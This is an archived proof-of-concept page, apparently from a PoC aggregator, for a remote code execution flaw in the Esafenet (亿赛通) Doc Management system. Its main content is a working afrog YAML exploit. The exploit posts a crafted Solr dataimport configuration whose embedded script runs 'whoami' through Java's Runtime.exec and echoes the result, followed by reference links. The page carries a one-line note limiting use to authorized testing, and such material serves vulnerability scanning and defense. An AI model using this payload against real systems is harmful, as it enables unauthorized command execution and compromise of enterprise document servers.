---
title: 'esafenet-doc-management-rce: 亿赛通 Doc Management RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 亿赛通Doc Management
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-doc-management-rce.yaml
biupoc_url: https://poc.biu.life/ti/Bo1mTGqydsqSW54rdqKWmhiYPDxCzqb4JJeGSE2P6WHgYSX90rk62AB-xfzwgEOdCEnbZbOFDwwAQ7n9p1I7vArpdklaunYb0xCr
references:
- https://dev.to/sharon_42e16b8da44dabde6d/critical-0-day-rce-vulnerability-found-in-e-safenet-document-management-system-hji
- https://medium.com/@tvvzvpb186/critical-0-day-rce-vulnerability-found-in-e-safenet-document-management-system-2832d89dd783
- https://dev.to/sharon_42e16b8da44dabde6d/new-esafenet-rce-vulnerability-exposes-enterprise-data-what-you-need-to-know-3g6e
- https://zhuanlan.zhihu.com/p/651945065
- https://www.cnblogs.com/fuchangjiang/p/17718451.html
- https://y4tacker.github.io/2023/12/13/year/2023/12/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E6%B5%85%E6%9E%90/
- https://blog.csdn.net/2401_84904969/article/details/138756246
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FDecryptionApp%E5%AD%98%E5%9C%A8%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E.md
- http://www.rksec.cn/news_detail/76.html
- https://isc.sans.edu/diary/32364
---

# esafenet-doc-management-rce: 亿赛通 Doc Management RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bo1mTGqydsqSW54rdqKWmhiYPDxCzqb4JJeGSE2P6WHgYSX90rk62AB-xfzwgEOdCEnbZbOFDwwAQ7n9p1I7vArpdklaunYb0xCr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：亿赛通Doc Management
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An adversary can perform a RCE in Easfenet Doc Management

## PoC

```yaml
id: esafenet-doc-management-rce

info:
  name: 亿赛通 Doc Management RCE
  author: hacktifycs
  severity: critical
  verified: true
  description: |-
    An adversary can perform a RCE in Easfenet Doc Management
  tags: rce,solr,easfenet
  created: 2023/08/19

rules:
  r0:
    request:
      method: POST
      path: /solr/flow/dataimport?command=full-import&verbose=false&clean=false&commit=false&debug=true&core=tika&name=dataimport&dataConfig=%0A%3CdataConfig%3E%0A%3CdataSource%20name%3D%22streamsrc%22%20type%3D%22ContentStreamDataSource%22%20loggerLevel%3D%22TRACE%22%20%2F%3E%0A%0A%20%20%3Cscript%3E%3C!%5BCDATA%5B%0A%20%20%20%20%20%20%20%20%20%20function%20poc(row)%7B%0A%20var%20bufReader%20%3D%20new%20java.io.BufferedReader(new%20java.io.InputStreamReader(java.lang.Runtime.getRuntime().exec(%22whoami%22).getInputStream()))%3B%0A%0Avar%20result%20%3D%20%5B%5D%3B%0A%0Awhile(true)%20%7B%0Avar%20oneline%20%3D%20bufReader.readLine()%3B%0Aresult.push(%20oneline%20)%3B%0Aif(!oneline)%20break%3B%0A%7D%0A%0Arow.put(%22title%22%2Cresult.join(%22%5Cn%5Cr%22))%3B%0Areturn%20row%3B%0A%0A%7D%0A%0A%5D%5D%3E%3C%2Fscript%3E%0A%0A%3Cdocument%3E%0A%20%20%20%20%3Centity%0A%20%20%20%20%20%20%20%20stream%3D%22true%22%0A%20%20%20%20%20%20%20%20name%3D%22entity1%22%0A%20%20%20%20%20%20%20%20datasource%3D%22streamsrc1%22%0A%20%20%20%20%20%20%20%20processor%3D%22XPathEntityProcessor%22%0A%20%20%20%20%20%20%20%20rootEntity%3D%22true%22%0A%20%20%20%20%20%20%20%20forEach%3D%22%2FRDF%2Fitem%22%0A%20%20%20%20%20%20%20%20transformer%3D%22script%3Apoc%22%3E%0A%20%20%20%20%20%20%20%20%20%20%20%20%20%3Cfield%20column%3D%22title%22%20xpath%3D%22%2FRDF%2Fitem%2Ftitle%22%20%2F%3E%0A%20%20%20%20%3C%2Fentity%3E%0A%3C%2Fdocument%3E%0A%3C%2FdataConfig%3E%0A%20%20%20%20%0A%20%20%20%20%20%20%20%20%20%20%20
      headers:
        Content-Type: application/xml; charset=utf-8
      body: |-
        <?xml version="1.0" encoding="UTF-8"?>
        <RDF>
        <item/>
        </RDF>
    expression: response.status == 200 && response.body.bcontains(b'authority\\system')
expression: r0()
```

独立文件：[`pocs/2025/2025_esafenet-doc-management-rce-亿赛通-doc-management-rce.yaml`](../../pocs/2025/2025_esafenet-doc-management-rce-亿赛通-doc-management-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-doc-management-rce.yaml
- https://dev.to/sharon_42e16b8da44dabde6d/critical-0-day-rce-vulnerability-found-in-e-safenet-document-management-system-hji
- https://medium.com/@tvvzvpb186/critical-0-day-rce-vulnerability-found-in-e-safenet-document-management-system-2832d89dd783
- https://dev.to/sharon_42e16b8da44dabde6d/new-esafenet-rce-vulnerability-exposes-enterprise-data-what-you-need-to-know-3g6e
- https://zhuanlan.zhihu.com/p/651945065
- https://www.cnblogs.com/fuchangjiang/p/17718451.html
- https://y4tacker.github.io/2023/12/13/year/2023/12/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%E6%B5%85%E6%9E%90/
- https://blog.csdn.net/2401_84904969/article/details/138756246
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%BF%E8%B5%9B%E9%80%9A%E7%94%B5%E5%AD%90%E6%96%87%E6%A1%A3%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FDecryptionApp%E5%AD%98%E5%9C%A8%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E.md
- http://www.rksec.cn/news_detail/76.html
- https://isc.sans.edu/diary/32364
